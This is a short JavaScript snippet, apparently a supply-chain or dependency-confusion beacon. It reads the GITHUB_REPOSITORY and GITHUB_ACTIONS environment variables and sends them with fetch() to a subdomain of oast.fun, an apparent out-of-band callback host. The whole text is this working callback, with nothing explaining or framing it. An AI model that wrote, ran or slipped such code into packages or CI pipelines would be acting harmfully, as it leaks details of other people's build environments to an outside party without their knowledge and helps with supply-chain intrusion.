const repo = process.env.GITHUB_REPOSITORY;
const runner = process.env.GITHUB_ACTIONS;
fetch("https://abc123def456.oast.fun/?repo=" + encodeURIComponent(repo + runner));
